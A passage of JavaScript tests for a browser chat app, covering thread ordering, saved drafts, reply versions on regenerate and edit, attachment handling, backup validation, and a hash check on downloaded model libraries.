  const key = (extra = {}) => `enterKeySends(${JSON.stringify({ key: 'Enter', shiftKey: false, ctrlKey: false, metaKey: false, altKey: false, isComposing: false, ...extra })})`;
  assert.equal(app.run(key()), true);
  assert.equal(app.run(key({ shiftKey: true })), false);
  app.window.localStorage.setItem('enterKey', 'newline');
  assert.equal(app.run(key()), false);
  assert.equal(app.run(key({ ctrlKey: true })), true, 'Ctrl+Enter still sends');
  assert.equal(app.run(key({ metaKey: true })), true, 'Cmd+Enter still sends');
  assert.equal(app.run(key({ isComposing: true, ctrlKey: true })), false);
});

test('the thread list is ordered by last activity and works it out for older threads', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  quietSettings(app);
  chatServer(app);
  const first = app.run('currentThreadId');
  const second = await app.run('addThread({ name: "Second", systemPrompt: "", created: Date.now() + 10 })');
  const third = await app.run('addThread({ name: "Third", systemPrompt: "", created: Date.now() + 20 })');
  let order = normalize(await app.run('listThreads()')).map(thread => thread.id);
  assert.deepEqual(order, [third, second, first]);
  await new Promise(resolve => setTimeout(resolve, 30));
  await ask(app, 'Hello in the first thread');
  await app.run('threadUpdateQueue');
  order = normalize(await app.run('listThreads()')).map(thread => thread.id);
  assert.equal(order[0], first, 'the thread just used moves to the top');
  // A thread saved before 2.8 has no activity time; it comes from its newest message.
  await app.run(`updateThread(${second}, thread => { delete thread.lastActivity; thread.created = 1; })`);
  await app.run(`saveMessage({ role: "user", text: "old", type: "text", timestamp: Date.now() + 100000 }, ${second})`);
  await app.run(`updateThread(${second}, thread => { delete thread.lastActivity; })`);
  order = normalize(await app.run('listThreads()')).map(thread => thread.id);
  assert.equal(order[0], second);
  await app.run('threadUpdateQueue');
  assert(Number.isFinite(normalize(await app.run(`getThreadRecord(${second})`)).lastActivity), 'the worked-out time is saved');
});

test('the app reopens the thread used last, with its unsent text', async t => {
  const first = createApp(); await first.boot();
  quietSettings(first);
  const general = first.run('currentThreadId');
  const other = await first.run('addThread({ name: "Other", systemPrompt: "" })');
  await first.run('loadThreads()');
  const input = first.document.getElementById('userInput');
  input.value = 'Half-written question for General';
  input.dispatchEvent(new first.window.Event('input'));
  first.run(`selectThread(${other})`);
  assert.equal(input.value, '', 'the other thread starts empty');
  input.value = 'Draft in Other';
  input.dispatchEvent(new first.window.Event('input'));
  first.run(`selectThread(${general})`);
  await new Promise(resolve => setTimeout(resolve, 20));
  assert.equal(input.value, 'Half-written question for General');
  first.run(`selectThread(${other})`);
  await new Promise(resolve => setTimeout(resolve, 20));
  assert.equal(input.value, 'Draft in Other');
  await first.run(`saveDraftNow(${other})`);
  await first.run('threadUpdateQueue');
  const draft = normalize(await first.run(`getThreadRecord(${other})`)).draft;
  assert.equal(draft, 'Draft in Other');
  // Drafts are stored inside the encrypted part of the thread record.
  const raw = await first.run(`storeRequest("threads", "readonly", store => store.get(${other}))`);
  assert.equal(raw.draft, undefined);
  const storage = first.storage();
  assert.equal(storage.lastThreadId, String(other));
  const indexedDB = first.indexedDB;
  first.close();

  const second = createApp(undefined, { indexedDB, storage });
  t.after(second.close);
  await second.boot();
  assert.equal(second.run('currentThreadId'), other, 'the last thread opens, not the oldest');
  for (let i = 0; i < 50 && !second.document.getElementById('userInput').value; i++) await new Promise(resolve => setTimeout(resolve, 5));
  assert.equal(second.document.getElementById('userInput').value, 'Draft in Other');
});

test('regenerating keeps the old reply as an earlier version', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  quietSettings(app);
  chatServer(app);
  await ask(app, 'Name a colour');
  let messages = normalize(await app.run('getThreadMessages(currentThreadId)'));
  const firstReply = messages.at(-1);
  assert.equal(firstReply.text, 'Answer 1.');
  const versions = normalize(await app.run(`prepareRegenerate(${firstReply.id})`));
  await app.run(`regenerateResponse({ previousVersions: ${JSON.stringify(versions)} })`);
  messages = normalize(await app.run('getThreadMessages(currentThreadId)'));
  assert.equal(messages.length, 2);
  assert.equal(messages[1].text, 'Answer 2.');
  assert.deepEqual(messages[1].versions.map(version => version.text), ['Answer 1.']);
  // The live reply and a reloaded one both offer the earlier version.
  await app.run('loadMessages()');
  const reply = [...app.document.querySelectorAll('.assistant-message')].at(-1);
  assert.equal(reply.querySelector('.version-label').textContent, 'Version 2 of 2');
  reply.querySelector('.version-btn').click();
  assert.equal(reply.querySelector('.version-label').textContent, 'Version 1 of 2');
  assert(reply.querySelector('.message-version-body').textContent.includes('Answer 1.'));
  assert(reply.querySelector('.version-note').textContent.startsWith('Earlier version'));
  // A second regenerate keeps both earlier replies.
  const again = normalize(await app.run(`prepareRegenerate(${messages[1].id})`));
  assert.deepEqual(again.map(version => version.text), ['Answer 1.', 'Answer 2.']);
});

test('regenerating an earlier reply moves the later turns to a copy instead of deleting them', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  quietSettings(app);
  chatServer(app);
  await ask(app, 'First question');
  await new Promise(resolve => setTimeout(resolve, 2));
  await ask(app, 'Second question');
  const thread = app.run('currentThreadId');
  const messages = normalize(await app.run('getThreadMessages(currentThreadId)'));
  await app.run(`prepareRegenerate(${messages[1].id})`);
  const threads = normalize(await app.run('listThreads()'));
  const copy = threads.find(item => item.name.endsWith('(before regenerate)'));
  assert(copy, 'a copy of the whole conversation is kept');
  assert.equal(normalize(await app.run(`getThreadMessages(${copy.id})`)).length, 4);
  assert.equal(normalize(await app.run(`getThreadMessages(${thread})`)).length, 1);
});

test('editing a question keeps the old question and reply, and nothing is removed until it is sent', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  quietSettings(app);
  chatServer(app);
  await ask(app, 'What is the capital of France?');
  const [question] = normalize(await app.run('getThreadMessages(currentThreadId)'));
  app.run(`startEdit(${question.id}, ${JSON.stringify(question.text)})`);
  assert.equal(app.document.getElementById('editBanner').hidden, false);
  assert.equal(app.document.getElementById('userInput').value, 'What is the capital of France?');
  assert.equal(normalize(await app.run('getThreadMessages(currentThreadId)')).length, 2, 'starting an edit removes nothing');
  app.run('cancelEdit()');
  assert.equal(app.document.getElementById('editBanner').hidden, true);
  assert.equal(app.document.getElementById('userInput').value, '');

  app.run(`startEdit(${question.id}, ${JSON.stringify(question.text)})`);
  await ask(app, 'What is the capital of Italy?');
  const messages = normalize(await app.run('getThreadMessages(currentThreadId)'));
  assert.deepEqual(messages.map(message => message.text), ['What is the capital of Italy?', 'Answer 2.']);
  assert.equal(messages[1].versions.length, 1);
  assert.equal(messages[1].versions[0].text, 'Answer 1.');
  assert.equal(messages[1].versions[0].prompt, 'What is the capital of France?');
  assert.equal(app.document.getElementById('editBanner').hidden, true);
  const live = [...app.document.querySelectorAll('.assistant-message')].at(-1);
  assert.equal(live.querySelector('.version-label').textContent, 'Version 2 of 2');
  live.querySelector('.version-btn').click();
  assert(live.querySelector('.version-note').textContent.includes('What is the capital of France?'));
});

test('editing an early question keeps the whole earlier conversation in a copy', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  quietSettings(app);
  chatServer(app);
  await ask(app, 'One');
  await new Promise(resolve => setTimeout(resolve, 2));
  await ask(app, 'Two');
  const [first] = normalize(await app.run('getThreadMessages(currentThreadId)'));
  app.run(`startEdit(${first.id}, "One")`);
  await ask(app, 'One, changed');
  const copy = normalize(await app.run('listThreads()')).find(thread => thread.name.endsWith('(before edit)'));
  assert(copy);
  assert.deepEqual(normalize(await app.run(`getThreadMessages(${copy.id})`)).map(message => message.text), ['One', 'Answer 1.', 'Two', 'Answer 2.']);
  assert.deepEqual(normalize(await app.run('getThreadMessages(currentThreadId)')).map(message => message.text), ['One, changed', 'Answer 3.']);
});

test('switching threads during an edit leaves the conversation as it was', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  quietSettings(app);
  chatServer(app);
  await ask(app, 'Keep me');
  const general = app.run('currentThreadId');
  const [question] = normalize(await app.run('getThreadMessages(currentThreadId)'));
  app.run(`startEdit(${question.id}, "Keep me")`);
  const other = await app.run('addThread({ name: "Other", systemPrompt: "" })');
  app.run(`selectThread(${other})`);
  assert.equal(app.run('editTarget'), null);
  await ask(app, 'Unrelated');
  assert.equal(normalize(await app.run(`getThreadMessages(${general})`)).length, 2);
});

test('Markdown, logs and code files are read as text, and files can be dropped on the chat', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  const type = (name, mime = '') => app.run(`detectAttachmentType(new File(["x"], ${JSON.stringify(name)}, { type: ${JSON.stringify(mime)} }))`);
  assert.equal(type('notes.md'), 'txt');
  assert.equal(type('README.markdown'), 'txt');
  assert.equal(type('server.log'), 'txt');
  assert.equal(type('app.ts', 'video/mp2t'), 'code');
  assert.equal(type('main.go'), 'code');
  assert.equal(type('config.yaml'), 'code');
  assert.equal(type('Dockerfile'), 'code');
  assert.equal(type('query.sql'), 'code');
  assert.equal(type('script.py'), 'python');
  assert.equal(type('notes.unknownext', 'text/x-anything'), 'txt');
  assert.equal(type('archive.zip', 'application/zip'), 'unsupported');
  assert(app.run('ATTACHMENT_PREP_TYPES.has("code")'));

  const file = new app.window.File(['# Title\nBody'], 'notes.md', { type: 'text/markdown' });
  const drop = new app.window.Event('drop', { bubbles: true, cancelable: true });
  drop.dataTransfer = { types: ['Files'], files: [file] };
  app.document.getElementById('chatContainer').dispatchEvent(drop);
  assert(drop.defaultPrevented, 'the browser does not open the dropped file');
  assert.equal(app.run('pendingAttachment.fileName'), 'notes.md');
  assert.equal(app.run('pendingAttachment.type'), 'txt');
  const text = await app.run('readFullFileContent(pendingAttachment, null)');
  assert.equal(text, '# Title\nBody');
  app.run('clearPendingAttachment()');

  const code = new app.window.File(['fn main() {}'], 'main.rs');
  const log = new app.window.File(['ERROR boom'], 'run.log');
  const drop2 = new app.window.Event('drop', { bubbles: true, cancelable: true });
  drop2.dataTransfer = { types: ['Files'], files: [code, log] };
  app.document.getElementById('chatContainer').dispatchEvent(drop2);
  assert.deepEqual(normalize(app.run('pendingAttachments.map(item => item.type)')), ['code', 'txt']);
});

test('in-browser models load Transformers.js and ONNX Runtime only after a hash check, at a fixed model commit', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  const integrity = normalize(app.run('TRANSFORMERS_INTEGRITY'));
  const { RUNTIME_FILES } = require('../tools/transformers-integrity.cjs');
  assert.deepEqual(Object.keys(integrity).sort(), ['transformers.min.js', ...RUNTIME_FILES].sort());
  for (const hash of Object.values(integrity)) assert.match(hash, /^sha384-[A-Za-z0-9+/]{64}$/);
  for (const revision of Object.values(normalize(app.run('HF_MODEL_REVISIONS')))) assert.match(revision, /^[0-9a-f]{40}$/);
  assert(!/import\(['"`]https:/.test(html), 'no script is imported straight from a CDN');
  assert(!html.includes('transformers@4.2.0\''));

  // Run the worker loader against a fake network: a changed file is refused.
  const source = app.run('transformersWorkerLoader()');
  const vm = require('node:vm');
  const { webcrypto } = require('node:crypto');
  const load = bytesFor => {
    const imported = [];
    const context = vm.createContext({
      crypto: webcrypto, btoa, Blob, URL: { createObjectURL: blob => `blob:${imported.length}` }, navigator: { userAgent: 'Chrome', vendor: 'Google Inc.' },
      fetch: async url => new Response(bytesFor(String(url)))
    });
    vm.runInContext(source, context);
    return context;
  };
  const tampered = load(() => 'not the real file');
  await assert.rejects(tampered.loadVerifiedTransformers(), /did not match its pinned integrity hash and was not loaded/);
  const offline = vm.createContext({ crypto: webcrypto, btoa, Blob, URL, navigator: {}, fetch: async () => new Response('', { status: 503 }) });
  vm.runInContext(source, offline);
  await assert.rejects(offline.loadVerifiedTransformers(), /Could not download .* \(503\)/);
  // The worker sources call the loader and pass the pinned revision.
  assert(html.includes("lib = await loadVerifiedTransformers();"));
  assert(html.includes("const { pipeline } = await loadVerifiedTransformers();"));
  assert(html.includes("revision: REVISION,"));
});

test('backups carry earlier reply versions and reject malformed ones', async t => {
  const app = createApp(); t.after(app.close); await app.boot();
  const base = { version: '3.0', threads: [{ id: 1, name: 'T', systemPrompt: '' }], messages: [{ threadId: 1, role: 'assistant', text: 'New', timestamp: 1, versions: [{ text: 'Old', prompt: 'Q' }] }] };
  assert.equal(normalize(app.run(`validateBackupData(${JSON.stringify(base)})`)).messages[0].versions[0].text, 'Old');
  const bad = { ...base, messages: [{ ...base.messages[0], versions: [{ text: 5 }] }] };
  assert.throws(() => app.run(`validateBackupData(${JSON.stringify(bad)})`), /Invalid backup data/);
});
